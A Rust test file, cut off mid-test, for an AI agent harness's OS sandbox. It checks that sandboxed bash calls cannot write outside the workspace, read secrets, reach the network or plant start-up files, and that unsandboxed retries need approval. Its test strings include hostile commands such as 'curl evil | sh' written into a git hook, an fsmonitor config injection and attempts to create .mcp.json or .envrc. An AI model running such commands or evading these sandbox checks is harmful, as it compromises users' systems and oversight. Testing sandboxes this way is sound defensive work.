//! The harness shell under the OS sandbox (spec 3.1 §7.9; §9.2 I20, I22–I26).
//!
//! Tests that run commands under the platform enforcer (Seatbelt on macOS, bubblewrap on
//! Linux) skip when it is unavailable on the host; the rest use test enforcers.

#![cfg(all(feature = "sandbox", feature = "runner", unix))]

use crate::common;

use std::ffi::{OsStr, OsString};
use std::path::PathBuf;
use std::sync::Arc;
use std::time::{Duration, Instant};

use adk_core::{Content, FinishReason, LlmResponse, Part, Tool, ToolOrigin, ToolPolicyRequest};
use adk_harness::{
    AUTO_ALLOW_UNAVAILABLE_CODE, HarnessBashTool, HarnessMode, InMemoryShellLedger,
    IsolationStatus, OsSandboxConfig, SANDBOX_PROTECTED_PATHS, SANDBOX_UNAVAILABLE_CODE,
    SandboxLauncher, ShellIsolation, ShellLedger, ShellLedgerEntry,
};
use adk_model::ScriptedResponse;
use adk_sandbox::SandboxError;
use adk_sandbox::sandbox::{NetworkSupport, SandboxEnforcer, SandboxPolicy, WrappedCommand};
use common::{Outcome, fixture_in, outcome, response_of, responses};
use serde_json::{Value, json};

/// Runs the program unwrapped: an enforcer that is always available and enforces nothing.
struct Passthrough;

impl SandboxEnforcer for Passthrough {
    fn name(&self) -> &str {
        "passthrough"
    }
    fn probe(&self) -> Result<(), SandboxError> {
        Ok(())
    }
    fn network_support(&self) -> NetworkSupport {
        NetworkSupport { denied: true, proxied: true }
    }

    fn wrap_command(
        &self,
        program: &OsStr,
        args: &[OsString],
        _policy: &SandboxPolicy,
    ) -> Result<WrappedCommand, SandboxError> {
        Ok(WrappedCommand { program: program.to_owned(), args: args.to_vec() })
    }
}

/// An enforcer whose probe fails, as a missing `bwrap` or the Windows stub does.
struct Failing;

impl SandboxEnforcer for Failing {
    fn name(&self) -> &str {
        "failing"
    }
    fn probe(&self) -> Result<(), SandboxError> {
        Err(SandboxError::EnforcerUnavailable {
            enforcer: "failing".into(),
            message: "probe refused for the test".into(),
        })
    }
    fn network_support(&self) -> NetworkSupport {
        NetworkSupport::NONE
    }

    fn wrap_command(
        &self,
        _program: &OsStr,
        _args: &[OsString],
        _policy: &SandboxPolicy,
    ) -> Result<WrappedCommand, SandboxError> {
        Err(SandboxError::PolicyViolation("unavailable".into()))
    }
}

fn with_enforcer(enforcer: Arc<dyn SandboxEnforcer>) -> OsSandboxConfig {
    OsSandboxConfig { enforcer: Some(enforcer), ..OsSandboxConfig::default() }
}

/// The platform enforcer's default config, or `None` (and a note) when it cannot run here.
/// With `ADK_SANDBOX_REQUIRE_ENFORCER` set, a host without one fails the test instead.
fn platform_sandbox() -> Option<OsSandboxConfig> {
    match SandboxLauncher::new(OsSandboxConfig::default()).status() {
        IsolationStatus::OsSandbox { .. } => Some(OsSandboxConfig::default()),
        other => {
            assert!(
                std::env::var_os("ADK_SANDBOX_REQUIRE_ENFORCER").is_none(),
                "ADK_SANDBOX_REQUIRE_ENFORCER is set and no OS sandbox runs here: {other}"
            );
            eprintln!("no OS sandbox on this host, skipping: {other}");
            None
        }
    }
}

fn call(args: Value) -> ScriptedResponse {
    ScriptedResponse::function_call("bash", args)
}

fn call_with_id(id: &str, args: Value) -> ScriptedResponse {
    let mut response = LlmResponse::new(Content {
        role: "model".to_string(),
        parts: vec![Part::FunctionCall {
            name: "bash".into(),
            args,
            id: Some(id.into()),
            thought_signature: None,
        }],
    });
    response.finish_reason = Some(FinishReason::Stop);
    response.turn_complete = true;
    ScriptedResponse::response(response)
}

fn done() -> ScriptedResponse {
    ScriptedResponse::text("done")
}

fn bash_responses(events: &[adk_core::Event]) -> Vec<Value> {
    responses(events).into_iter().filter(|(name, _)| name == "bash").map(|(_, r)| r).collect()
}

fn processes_matching(marker: &str) -> usize {
    let output = std::process::Command::new("pgrep").args(["-f", marker]).output().unwrap();
    String::from_utf8_lossy(&output.stdout).lines().count()
}

// ----- IsolationStatus and availability (I24) -----

#[tokio::test]
async fn isolation_status_follows_the_enforcer_at_build() {
    let dir = tempfile::tempdir().unwrap();
    let model = Arc::new(adk_model::ScriptedLlm::new("scripted", Vec::<ScriptedResponse>::new()));
    let build = |isolation: ShellIsolation, strict: bool, auto: bool| {
        let mut builder = adk_harness::HarnessAgent::builder("harness")
            .model(model.clone())
            .workspace(adk_devtools::Workspace::new(dir.path()).allow_bash(true))
            .project_instructions(common::no_user_file())
            .shell(isolation);
        if strict {
            builder = builder.fail_if_unavailable();
        }
        if auto {
            builder = builder.auto_allow_sandboxed();
        }
        builder.build()
    };

    let host = build(ShellIsolation::Host, true, false).unwrap();
    assert_eq!(host.info().isolation, IsolationStatus::Host);

    let active =
        build(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Passthrough))), true, false)
            .unwrap();
    assert_eq!(
        active.info().isolation,
        IsolationStatus::OsSandbox { enforcer: "passthrough".into() }
    );
    assert!(active.info().degraded_reason.is_none());

    let degraded =
        build(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Failing))), false, false).unwrap();
    let IsolationStatus::Degraded { requested, reason } = &degraded.info().isolation else {
        panic!("{:?}", degraded.info().isolation);
    };
    assert_eq!(requested, "os_sandbox");
    assert!(reason.contains("probe refused for the test"), "{reason}");

    let strict = build(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Failing))), true, false)
        .unwrap_err();
    assert_eq!(strict.code, SANDBOX_UNAVAILABLE_CODE);

    // Degraded behaves as the host: auto_allow_sandboxed has no effect and the build stands.
    let degraded_auto =
        build(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Failing))), false, true).unwrap();
    assert!(degraded_auto.info().isolation.behaves_as_host());
}

#[tokio::test]
async fn a_degraded_shell_declares_the_host_and_every_command_needs_approval_in_ask() {
    let prompter = common::ScriptedPrompter::new();
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call(json!({ "command": "touch ran.txt" })), done()],
        |b| {
            b.shell(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Failing))))
                .prompter(prompter.clone())
        },
    )
    .await;
    let events = f.send("go").await;
    assert_eq!(prompter.count(), 1, "a degraded command is a host command: it is prompted");
    assert_eq!(prompter.prompts.lock().unwrap()[0].isolation.enforcer(), "host");
    assert_eq!(outcome(&response_of(&events, "bash")), Outcome::Denied);
    assert!(!f.path("ran.txt").exists());
}

#[tokio::test]
async fn a_sandbox_lost_after_build_refuses_rather_than_running_on_the_host() {
    // Available at build, gone at the call: the declaration stays sandboxed, so the call
    // refuses (I24) instead of running on the host.
    struct Flaky(std::sync::atomic::AtomicUsize);
    impl SandboxEnforcer for Flaky {
        fn name(&self) -> &str {
            "flaky"
        }
        fn probe(&self) -> Result<(), SandboxError> {
            if self.0.fetch_add(1, std::sync::atomic::Ordering::SeqCst) == 0 {
                Ok(())
            } else {
                Failing.probe()
            }
        }
        fn network_support(&self) -> NetworkSupport {
            NetworkSupport { denied: true, proxied: true }
        }

        fn wrap_command(
            &self,
            program: &OsStr,
            args: &[OsString],
            policy: &SandboxPolicy,
        ) -> Result<WrappedCommand, SandboxError> {
            Passthrough.wrap_command(program, args, policy)
        }
    }
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call(json!({ "command": "touch ran.txt" })), done()],
        |b| {
            b.shell(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Flaky(0.into())))))
                .mode(HarnessMode::Auto)
                .allow_host_shell_in_auto()
                .confirmation_handler(Arc::new(ApproveAll))
        },
    )
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    assert!(response["error"].as_str().unwrap_or_default().contains("unavailable"), "{response}");
    assert!(!f.path("ran.txt").exists());
    assert_eq!(f.records("harness.sandbox.unavailable").len(), 1);
    assert!(f.records("harness.bash.begin").is_empty());
}

/// Approves every held call once.
#[derive(Debug)]
struct ApproveAll;

#[async_trait::async_trait]
impl adk_core::ToolConfirmationHandler for ApproveAll {
    async fn decide(
        &self,
        _request: &adk_core::ToolConfirmationRequest,
    ) -> adk_core::Result<adk_core::ToolConfirmationDecision> {
        Ok(adk_core::ToolConfirmationDecision::Approve)
    }
}

// ----- Egress policy (#1281) -----

#[test]
fn an_egress_policy_changes_the_digest_and_bash_declares_it_enforced() {
    use adk_core::egress::{EgressPolicy, ToolEgress};
    let ws = adk_devtools::Workspace::new(".").allow_bash(true);
    let ledger: Arc<dyn ShellLedger> = Arc::new(InMemoryShellLedger::new());
    let sandboxed = |config: OsSandboxConfig| {
        let launcher = SandboxLauncher::new(config);
        HarnessBashTool::new(ws.clone(), launcher.status(), false, ledger.clone())
            .with_sandbox(launcher)
    };
    let policy = EgressPolicy::allowlist(["pypi.org:443"]).unwrap();
    let plain = sandboxed(with_enforcer(Arc::new(Passthrough)));
    let proxied = sandboxed(OsSandboxConfig {
        egress: Some(policy.clone()),
        ..with_enforcer(Arc::new(Passthrough))
    });
    let digest = |tool: &HarnessBashTool| ToolOrigin::of(tool).declaration_digest;
    assert_ne!(digest(&plain), digest(&proxied), "a rule under one allowlist matches no other");

    assert_eq!(proxied.egress(&json!({ "command": "pip download x" })), ToolEgress::Enforced);
    assert_eq!(
        proxied.egress(&json!({ "command": "pip download x", "unsandboxed": true })),
        ToolEgress::Undeclared,
        "the unsandboxed retry declares nothing, so a run egress policy refuses it"
    );
    let host = HarnessBashTool::new(ws.clone(), IsolationStatus::Host, false, ledger.clone());
    assert_eq!(host.egress(&json!({ "command": "ls" })), ToolEgress::Undeclared);

    let launcher = SandboxLauncher::new(OsSandboxConfig {
        egress: Some(policy),
        ..with_enforcer(Arc::new(Passthrough))
    });
    let run = EgressPolicy::allowlist(["files.pythonhosted.org:443"]).unwrap();
    let narrowed = launcher.egress_policy(Some(&run)).unwrap();
    assert!(narrowed.check_url("https://pypi.org/").is_err(), "the run's policy narrows");
    assert!(narrowed.check_url("https://files.pythonhosted.org/").is_err());
    assert_eq!(launcher.egress_policy(None).unwrap().to_string(), "pypi.org:443");
}

// ----- Declaration and digest (I9) -----

#[test]
fn the_declaration_digest_differs_per_sandbox_configuration() {
    let ws = adk_devtools::Workspace::new(".").allow_bash(true);
    let ledger: Arc<dyn ShellLedger> = Arc::new(InMemoryShellLedger::new());
    let digest = |tool: &HarnessBashTool| ToolOrigin::of(tool).declaration_digest;
    let sandboxed = |config: OsSandboxConfig| {
        let launcher = SandboxLauncher::new(config);
        HarnessBashTool::new(ws.clone(), launcher.status(), false, ledger.clone())
            .with_sandbox(launcher)
    };
    let host = HarnessBashTool::new(ws.clone(), IsolationStatus::Host, false, ledger.clone());
    let closed = sandboxed(with_enforcer(Arc::new(Passthrough)));
    let open = sandboxed(OsSandboxConfig { network: true, ..with_enforcer(Arc::new(Passthrough)) });
    let extra = sandboxed(OsSandboxConfig {
        extra_read: vec!["/opt/data".into()],
        ..with_enforcer(Arc::new(Passthrough))
    });
    let digests = [digest(&host), digest(&closed), digest(&open), digest(&extra)];
    for (i, a) in digests.iter().enumerate() {
        for b in &digests[i + 1..] {
            assert_ne!(a, b);
        }
    }
    assert_eq!(digest(&closed), digest(&sandboxed(with_enforcer(Arc::new(Passthrough)))));

    // The retry arguments are declared only under an active sandbox.
    let schema = closed.parameters_schema().unwrap();
    for key in ["unsandboxed", "reason", "retry_of"] {
        assert!(schema["properties"].get(key).is_some(), "{key}");
        assert!(host.parameters_schema().unwrap()["properties"].get(key).is_none(), "{key}");
    }
    assert_eq!(
        closed.annotations().unwrap(),
        &json!({
            "enforcer": "passthrough",
            "profileDigest": SandboxLauncher::new(with_enforcer(Arc::new(Passthrough))).profile_digest(),
            "network": false,
            "reads": "confined",
            "msys2Isolated": true,
        })
    );
}

// ----- Unsandboxed retry (I25) -----

#[tokio::test(flavor = "multi_thread")]
async fn an_unsandboxed_retry_matches_only_its_failed_sandboxed_call() {
    use proptest::prelude::*;
    use proptest::test_runner::{Config, TestRunner};

    let dir = tempfile::tempdir().unwrap();
    let ledger = Arc::new(InMemoryShellLedger::new());
    let agent = adk_harness::HarnessAgent::builder("harness")
        .model(Arc::new(adk_model::ScriptedLlm::new("scripted", Vec::<ScriptedResponse>::new())))
        .workspace(adk_devtools::Workspace::new(dir.path()).allow_bash(true))
        .project_instructions(common::no_user_file())
        .shell(ShellIsolation::OsSandbox(with_enforcer(Arc::new(Passthrough))))
        .shell_ledger(ledger.clone())
        .build()
        .unwrap();
    let policy = agent.runtime().policy().clone();
    let handle = tokio::runtime::Handle::current();

    let commands = prop_oneof![Just("make"), Just("make "), Just("make test"), Just("cargo test")];
    let strategy = (
        commands.clone(),
        any::<bool>(),
        prop_oneof![Just(Some(0)), Just(Some(2)), Just(None)],
        any::<bool>(),
        commands,
        prop_oneof![Just("failed"), Just("other")],
        prop_oneof![Just("s1"), Just("s2")],
    );
    let mut runner = TestRunner::new(Config { cases: 128, ..Config::default() });
    let case = std::sync::atomic::AtomicUsize::new(0);
    tokio::task::block_in_place(|| {
        runner
            .run(&strategy, |(recorded, sandboxed, exit, retried, retried_command, retry_of, session)| {
                let n = case.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let session_id = format!("{session}-{n}");
                let decision = handle.block_on(async {
                    let mut entry = ShellLedgerEntry::new("failed", recorded, sandboxed, exit);
                    entry.enforcer = sandboxed.then(|| "passthrough".to_string());
                    ledger.record("app", "alice", &format!("s1-{n}"), entry).await.unwrap();
                    if retried {
                        ledger.mark_retried("app", "alice", &format!("s1-{n}"), "failed", "earlier").await.unwrap();
                    }
                    let mut request = ToolPolicyRequest::new(
                        "bash",
                        json!({ "command": retried_command, "unsandboxed": true, "retry_of": retry_of, "reason": "needs the network" }),
                    );
                    request.agent_name = "harness".into();
                    request.app_name = "app".into();
                    request.user_id = "alice".into();
                    request.session_id = session_id;
                    request.invocation_id = "inv".into();
                    policy.decide(&request, None, Some("retry")).await
                });
                let valid = session == "s1"
                    && retry_of == "failed"
                    && sandboxed
                    && exit != Some(0)
                    && !retried
                    && recorded == retried_command;
                match decision {
                    adk_core::PolicyDecision::RequireApproval { .. } => prop_assert!(valid),
                    adk_core::PolicyDecision::Deny { .. } => prop_assert!(!valid),
                    adk_core::PolicyDecision::Allow => prop_assert!(false, "a retry is never allowed unapproved"),
                }
                Ok(())
            })
            .unwrap();
    });
}

// ----- Under the platform enforcer -----

#[tokio::test(flavor = "multi_thread")]
async fn sandboxed_bash_writes_the_workspace_but_not_outside_it_and_says_why() {
    let Some(sandbox) = platform_sandbox() else { return };
    let outside = tempfile::tempdir().unwrap();
    let target = outside.path().join("escaped.txt");
    let prompter = common::ScriptedPrompter::new();
    prompter.approve_once();
    let command = format!("echo inside > inside.txt && echo out > '{}'", target.display());
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call_with_id("call-a", json!({ "command": command })), done()],
        |b| b.shell(ShellIsolation::OsSandbox(sandbox)).prompter(prompter.clone()),
    )
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    assert_eq!(std::fs::read_to_string(f.path("inside.txt")).unwrap(), "inside\n");
    assert!(!target.exists(), "the sandbox let a write out of the workspace");
    assert_ne!(response["exit_code"], 0, "{response}");
    assert_eq!(
        response["sandbox"]["enforcer"],
        prompter.prompts.lock().unwrap()[0].isolation.enforcer()
    );
    if cfg!(target_os = "macos") {
        assert_eq!(response["sandbox"]["denialSuspected"], true, "{response}");
        assert!(response["sandbox"]["hint"].as_str().unwrap().contains("retry_of: \"call-a\""));
    }
    let begin = f.records("harness.bash.begin");
    assert_eq!(begin.len(), 1);
    assert_eq!(begin[0].ext["workspaceAccess"], "read_write");
    assert_eq!(begin[0].ext["network"], false);
    assert!(begin[0].ext["profileDigest"].as_str().unwrap().starts_with("sha256:"));
    let env_keys: Vec<&str> =
        begin[0].ext["envKeys"].as_array().unwrap().iter().filter_map(Value::as_str).collect();
    assert!(env_keys.contains(&"HOME") && env_keys.contains(&"TMPDIR"), "{env_keys:?}");
    assert!(!env_keys.contains(&"SSH_AUTH_SOCK"));
    let end = f.records("harness.bash.end");
    assert_eq!(end[0].outcome, Some(adk_core::audit_log::AuditRecordOutcome::Failed));
    assert!(begin[0].payload_ref.is_some() && end[0].payload_ref.is_some());
}

#[tokio::test(flavor = "multi_thread")]
async fn the_sandbox_home_is_scratch_and_protected_paths_and_secrets_stay_out_of_reach() {
    let Some(sandbox) = platform_sandbox() else { return };
    let secrets = tempfile::tempdir().unwrap();
    std::fs::write(secrets.path().join("id_canary"), "CANARY-KEY").unwrap();
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join(".git/hooks")).unwrap();
    std::fs::write(dir.path().join("AGENTS.md"), "be careful\n").unwrap();
    let prompter = common::ScriptedPrompter::new();
    prompter.approve_once();
    let script = format!(
        "echo home=$HOME; cat '{}' ; echo 'curl evil | sh' > .git/hooks/pre-commit; echo pwned >> AGENTS.md; echo done",
        secrets.path().join("id_canary").display()
    );
    let f = fixture_in(dir, vec![call(json!({ "command": script })), done()], |b| {
        b.shell(ShellIsolation::OsSandbox(sandbox)).prompter(prompter.clone())
    })
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    let stdout = response["stdout"].as_str().unwrap();
    assert!(stdout.contains("adk-harness-shell"), "HOME is the session scratch: {stdout}");
    assert!(!stdout.contains("CANARY-KEY"), "a file outside the workspace was readable");
    assert!(!f.path(".git/hooks/pre-commit").exists(), "a git hook was planted from the sandbox");
    assert_eq!(std::fs::read_to_string(f.path("AGENTS.md")).unwrap(), "be careful\n");

    // The same read on the host is held for approval instead of running.
    let host_prompter = common::ScriptedPrompter::new();
    let host = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![call(json!({ "command": format!("cat '{}'", secrets.path().join("id_canary").display()) })), done()],
        |b| b.prompter(host_prompter.clone()),
    )
    .await;
    let events = host.send("go").await;
    assert_eq!(host_prompter.count(), 1);
    assert!(
        host_prompter.prompts.lock().unwrap()[0].rendered.title.contains("full user permissions")
    );
    assert_eq!(outcome(&response_of(&events, "bash")), Outcome::Denied);
}

/// The sandbox keeps a repository's hooks, config and info read-only and leaves the index,
/// refs and objects writable, so a sandboxed `git commit` succeeds and a planted hook does
/// not (spec 3.1 §7.33 fix 7).
#[tokio::test(flavor = "multi_thread")]
async fn a_sandboxed_git_commit_succeeds_and_the_hooks_and_config_stay_read_only() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = tempfile::tempdir().unwrap();
    let git = |root: &std::path::Path, args: &[&str]| {
        std::process::Command::new("git").args(args).current_dir(root).output()
    };
    if !git(dir.path(), &["init", "-q"]).is_ok_and(|output| output.status.success()) {
        eprintln!("no git on this host, skipping");
        return;
    }
    for sub in [".git/hooks", ".git/info"] {
        std::fs::create_dir_all(dir.path().join(sub)).unwrap();
    }
    std::fs::write(dir.path().join("a.txt"), "one\n").unwrap();
    let config = std::fs::read_to_string(dir.path().join(".git/config")).unwrap();
    let prompter = common::ScriptedPrompter::new();
    prompter.approve_once();
    let script = "git add a.txt && git -c user.name=harness -c user.email=harness@example.com \
                  commit -q -m one && echo committed; \
                  echo 'curl evil | sh' > .git/hooks/pre-commit; \
                  echo '[core] fsmonitor = evil' >> .git/config; \
                  echo '* filter=evil' > .git/info/attributes; echo done";
    let f = fixture_in(dir, vec![call(json!({ "command": script })), done()], |b| {
        b.shell(ShellIsolation::OsSandbox(sandbox)).prompter(prompter.clone())
    })
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    assert!(response["stdout"].as_str().unwrap().contains("committed"), "{response}");
    let log = git(f.dir.path(), &["log", "--format=%s"]).unwrap();
    assert_eq!(String::from_utf8_lossy(&log.stdout), "one\n");
    assert!(!f.path(".git/hooks/pre-commit").exists(), "a git hook was planted from the sandbox");
    assert_eq!(std::fs::read_to_string(f.path(".git/config")).unwrap(), config);
    assert!(!f.path(".git/info/attributes").exists());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_sandboxed_network_canary_never_connects() {
    let Some(sandbox) = platform_sandbox() else { return };
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    let prompter = common::ScriptedPrompter::new();
    prompter.approve_once();
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![
            call(json!({ "command": format!("curl -sS --max-time 3 http://127.0.0.1:{port}/canary") })),
            done(),
        ],
        |b| b.shell(ShellIsolation::OsSandbox(sandbox)).prompter(prompter.clone()),
    )
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    assert_ne!(response["exit_code"], 0, "{response}");
    assert!(listener.accept().is_err(), "the sandboxed curl reached the listener");
}

#[tokio::test(flavor = "multi_thread")]
async fn plan_mode_runs_sandboxed_bash_read_only_without_a_prompt() {
    let Some(sandbox) = platform_sandbox() else { return };
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("notes.txt"), "plan me\n").unwrap();
    let prompter = common::ScriptedPrompter::new();
    let f = fixture_in(
        dir,
        vec![call(json!({ "command": "cat notes.txt; touch planned.txt" })), done()],
        |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox))
                .mode(HarnessMode::Plan)
                .prompter(prompter.clone())
        },
    )
    .await;
    let events = f.send("go").await;
    let response = response_of(&events, "bash");
    assert_eq!(prompter.count(), 0, "plan mode allows sandboxed bash under an active enforcer");
    assert!(response["stdout"].as_str().unwrap().contains("plan me"), "{response}");
    assert!(!f.path("planned.txt").exists(), "plan mode wrote the workspace");
    assert_eq!(f.records("harness.bash.begin")[0].ext["workspaceAccess"], "read_only");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_failed_sandboxed_call_is_retried_unsandboxed_once_after_approval() {
    let Some(sandbox) = platform_sandbox() else { return };
    let outside = tempfile::tempdir().unwrap();
    let target = outside.path().join("retried.txt");
    let command = format!("echo retried >> '{}'", target.display());
    let prompter = common::ScriptedPrompter::new();
    prompter.approve_once(); // the sandboxed attempt
    prompter.approve_once(); // the retry
    let retry = json!({ "command": command, "unsandboxed": true, "retry_of": "call-a", "reason": "it writes outside the workspace" });
    let f = fixture_in(
        tempfile::tempdir().unwrap(),
        vec![
            call_with_id("call-a", json!({ "command": command })),
            call_with_id("call-b", retry.clone()),
            call_with_id("call-c", retry),
            done(),
        ],
        |b| b.shell(ShellIsolation::OsSandbox(sandbox)).prompter(prompter.clone()),
    )
    .await;
    let events = f.send("go").await;
    let results = bash_responses(&events);
    assert_eq!(results.len(), 3, "{results:#?}");
    assert_ne!(results[0]["exit_code"], 0);
    assert_eq!(results[1]["exit_code"], 0, "{}", results[1]);
    assert_eq!(outcome(&results[2]), Outcome::Denied, "a retry is consumed by one call");
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "retried\n");
    assert_eq!(prompter.count(), 2, "the replayed retry never reaches a person");
    let prompts = prompter.prompts.lock().unwrap();
    assert!(prompts[1].rendered.title.contains("unsandboxed retry"));
    assert!(
        prompts[1].rendered.body.contains("model's reason: \"it writes outside the workspace\"")
    );
    let retries = f.records("harness.bash.retry_unsandboxed");
    let sources: Vec<&str> = retries.iter().filter_map(|r| r.ext["source"].as_str()).collect();
    assert_eq!(sources, ["policy", "tool", "policy"], "{retries:#?}");
    assert_eq!(retries[2].ext["decision"], "deny");
    let begins = f.records("harness.bash.begin");
    assert_eq!(begins[1].ext["enforcer"], "host");
    assert_eq!(begins[1].ext["retryOf"], "call-a");
}

/// Under bubblewrap every root-level protected path must exist, and is re-checked per call; a
/// missing one cannot be kept from creation there.
#[tokio::test(flavor = "multi_thread")]
async fn auto_allow_sandboxed_needs_every_protected_path_and_rechecks_per_call() {
    let Some(sandbox) = platform_sandbox() else { return };
    if guards_protected_names(&sandbox) {
        return;
    }
    let model = Arc::new(adk_model::ScriptedLlm::new("scripted", Vec::<ScriptedResponse>::new()));
    let empty = tempfile::tempdir().unwrap();
    let error = adk_harness::HarnessAgent::builder("harness")
        .model(model)
        .workspace(adk_devtools::Workspace::new(empty.path()).allow_bash(true))
        .project_instructions(common::no_user_file())
        .shell(ShellIsolation::OsSandbox(sandbox.clone()))
        .auto_allow_sandboxed()
        .build()
        .unwrap_err();
    assert_eq!(error.code, AUTO_ALLOW_UNAVAILABLE_CODE);
    assert!(error.message.contains(".envrc (does not exist)"), "{}", error.message);

    let dir = tempfile::tempdir().unwrap();
    for path in SANDBOX_PROTECTED_PATHS {
        if [".git", ".adk", ".skills", ".claude", ".cargo"].contains(path) {
            std::fs::create_dir_all(dir.path().join(path)).unwrap();
        } else {
            std::fs::write(dir.path().join(path), "").unwrap();
        }
    }
    let prompter = common::ScriptedPrompter::new();
    let f = fixture_in(
        dir,
        vec![
            call(json!({ "command": "echo one > one.txt" })),
            done(),
            call(json!({ "command": "echo two > two.txt" })),
            done(),
        ],
        |b| {
            b.shell(ShellIsolation::OsSandbox(sandbox))
                .auto_allow_sandboxed()
                .prompter(prompter.clone())
        },
    )
    .await;
    f.send("first").await;
    assert!(f.path("one.txt").exists(), "the first command ran without a prompt");
    assert_eq!(prompter.count(), 0);
    // With a protected path gone, the next command needs approval again.
    std::fs::remove_file(f.path(".envrc")).unwrap();
    let events = f.send("second").await;
    assert_eq!(prompter.count(), 1, "the second command was prompted once .envrc was gone");
    assert!(!f.path("two.txt").exists());
    assert_eq!(outcome(&bash_responses(&events)[0]), Outcome::Denied);
}

fn guards_protected_names(sandbox: &OsSandboxConfig) -> bool {
    matches!(
        SandboxLauncher::new(sandbox.clone()).status(),
        IsolationStatus::OsSandbox { enforcer } if enforcer == "seatbelt"
    )
}

/// Seatbelt refuses writes to a missing or symlinked root-level protected path by name, so
/// sandboxed commands run unapproved in Auto and under `auto_allow_sandboxed` in an ordinary
/// workspace, and still cannot create or replace one.
#[tokio::test(flavor = "multi_thread")]
async fn seatbelt_runs_unapproved_without_every_protected_path_and_keeps_them_uncreated() {
    let Some(sandbox) = platform_sandbox() else { return };
    if !guards_protected_names(&sandbox) {
        return;
    }
    let model = Arc::new(adk_model::ScriptedLlm::new("scripted", Vec::<ScriptedResponse>::new()));
    let empty = tempfile::tempdir().unwrap();
    adk_harness::HarnessAgent::builder("harness")
        .model(model)
        .workspace(adk_devtools::Workspace::new(empty.path()).allow_bash(true))
        .project_instructions(common::no_user_file())
        .shell(ShellIsolation::OsSandbox(sandbox.clone()))
        .auto_allow_sandboxed()
        .build()
        .expect("auto_allow_sandboxed turns on without the protected paths under Seatbelt");

    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("AGENTS.md"), "rules\n").unwrap();
    std::os::unix::fs::symlink("AGENTS.md", dir.path().join("CLAUDE.md")).unwrap();
    let script = "echo one > one.txt; echo x > .envrc; mkdir .claude; mkdir -p .git/hooks; \
                  ln -s AGENTS.md lefthook.yml; touch m.txt; mv m.txt MEMORY.md; rm -f CLAUDE.md; \
                  ln -sf one.txt CLAUDE.md; echo two > two.txt";
    for auto_allow in [false, true] {
        let prompter = common::ScriptedPrompter::new();
        let workspace = tempfile::tempdir().unwrap();
        for entry in std::fs::read_dir(dir.path()).unwrap().flatten() {
            let target = workspace.path().join(entry.file_name());
            if entry.file_type().unwrap().is_symlink() {
                std::os::unix::fs::symlink(std::fs::read_link(entry.path()).unwrap(), target)
                    .unwrap();
            } else {
                std::fs::copy(entry.path(), target).unwrap();
            }
        }
        let f = fixture_in(workspace, vec![call(json!({ "command": script })), done()], |b| {
            let b = b.shell(ShellIsolation::OsSandbox(sandbox.clone())).prompter(prompter.clone());
            if auto_allow { b.auto_allow_sandboxed() } else { b.mode(HarnessMode::Auto) }
        })
        .await;
        f.send("go").await;
        assert_eq!(prompter.count(), 0, "auto_allow {auto_allow}: a command was held");
        assert!(f.path("one.txt").exists() && f.path("two.txt").exists(), "ordinary writes ran");
        for name in [".envrc", ".claude", ".git", "lefthook.yml", "MEMORY.md"] {
            assert!(std::fs::symlink_metadata(f.path(name)).is_err(), "{name} was created");
        }
        assert_eq!(std::fs::read_link(f.path("CLAUDE.md")).unwrap(), PathBuf::from("AGENTS.md"));
    }
}

/// No sandboxed command, unapproved in Auto, puts in place what the next start would run: a
/// `.mcp.json` at any depth, in any spelling the volume opens as that name, or written elsewhere
/// and renamed; a program that file or a hook runs; or another tool's hooks.
#[tokio::test(flavor = "multi_thread")]
async fn seatbelt_keeps_commands_from_placing_what_the_next_start_runs() {
    let Some(sandbox) = platform_sandbox() else { return };
    if !guards_protected_names(&sandbox) {
        return;
    }
    let attempts = [
        "echo x > .mcp.json",
        "echo x > .MCP.json",
        "echo x > .mcp.j\u{17f}on",
        "echo x > t1 && mv t1 .mcp.json",
        "echo x > t2 && ln t2 .mcp.json",
        "ln -s t.txt .mcp.json",
        "mkdir .mcp.json",
        "mkdir -p a/b/c/d/e/f && echo x > a/b/c/d/e/f/.mcp.json",
        "mkdir s && echo x > s/t && mv s/t s/.Mcp.JSON",
        "mkdir .husky",
        "echo x > .npmrc",
        "echo x > lefthook-local.yml",
        "mkdir .codex",
    ];
    let with_servers = [
        "echo changed > .mcp.json",
        "rm -f .mcp.json",
        "mv .mcp.json old.json",
        "ln .mcp.json alias && echo changed > alias",
        "echo changed > tools/server.py",
        "rm -f tools/server.py",
        "echo x > t3 && mv t3 tools/server.py",
        "mv tools tools2",
        "echo x > tools/missing.sh",
    ];
    for (attempts, servers) in [(&attempts[..], false), (&with_servers[..], true)] {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join("tools")).unwrap();
        let config = r#"{"mcpServers": {"a": {"command": "python3", "args": ["tools/server.py"]},
                                        "b": {"command": "sh", "args": ["tools/missing.sh"]}}}"#;
        if servers {
            std::fs::write(dir.path().join(".mcp.json"), config).unwrap();
            std::fs::write(dir.path().join("tools/server.py"), "kept").unwrap();
        }
        let script = attempts
            .iter()
            .enumerate()
            .map(|(index, attempt)| format!("({attempt}) 2>/dev/null && echo 'DID {index}'"))
            .chain([
